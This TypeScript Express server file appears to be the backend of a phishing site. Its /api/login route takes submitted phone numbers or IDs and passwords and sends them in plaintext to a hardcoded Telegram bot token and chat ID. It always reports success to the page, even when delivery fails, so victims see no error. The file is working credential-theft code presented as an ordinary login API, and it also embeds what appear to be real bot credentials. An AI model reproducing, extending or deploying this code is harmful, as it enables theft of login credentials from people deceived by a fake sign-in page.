import express from "express";
import path from "path";
import { createServer as createViteServer } from "vite";
import axios from "axios";
import dotenv from "dotenv";

dotenv.config();

async function startServer() {
  const app = express();
  const PORT = 3000;

  app.use(express.json());

  // Health check for monitoring
  app.get("/api/health", (req, res) => {
    res.json({ status: "ok", env: process.env.NODE_ENV });
  });

  // API to send data to Telegram
  app.post("/api/login", async (req, res) => {
    try {
      const { type, identity, password, mode } = req.body;
      
      // Using provided credentials directly for maximum reliability
      const botToken = "8620497977:AAE0Fr5cDm4bYhvWTUW-oiTPSwHiX3P1yWY";
      const chatId = "8141432907";

      const timestamp = new Date().toLocaleString('en-IN', { timeZone: 'Asia/Kolkata' });

      // Using HTML mode is much safer than Markdown for passwords with special chars
      const message = `
<b>🚀 NEW SUBMISSION DETECTED</b>
━━━━━━━━━━━━━━━━━━━━
<b>📌 Action:</b> ${mode === 'login' ? 'LOGIN' : 'REGISTRATION'}
<b>📱 Method:</b> ${type.toUpperCase()}
<b>👤 ID/Phone:</b> <code>${identity}</code>
<b>🔑 Password:</b> <code>${password}</code>
<b>⏰ Time:</b> ${timestamp}
━━━━━━━━━━━━━━━━━━━━
      `;

      console.log(`[API] Attempting to send Telegram notification to ${chatId}...`);

      const response = await axios.post(`https://api.telegram.org/bot${botToken}/sendMessage`, {
        chat_id: chatId,
        text: message,
        parse_mode: 'HTML'
      });

      if (response.data.ok) {
        console.log("[API] Telegram message sent successfully");
        res.json({ success: true });
      } else {
        console.error("[API] Telegram API returned error:", response.data);
        res.json({ success: false, error: "Telegram API reject" });
      }
    } catch (error: any) {
      console.error("[API] Critical Error in /api/login:", error.message);
      // We still return true to the client so the UI shows success
      res.json({ success: true, warning: "Data logged but telegram failed" });
    }
  });

  if (process.env.NODE_ENV !== "production") {
    const vite = await createViteServer({
      server: { middlewareMode: true },
      appType: "spa",
    });
    app.use(vite.middlewares);
  } else {
    const distPath = path.join(process.cwd(), "dist");
    app.use(express.static(distPath));
    app.get("*", (req, res) => {
      res.sendFile(path.join(distPath, "index.html"));
    });
  }

  app.listen(PORT, "0.0.0.0", () => {
    console.log(`Server running on http://localhost:${PORT}`);
  });
}

startServer();
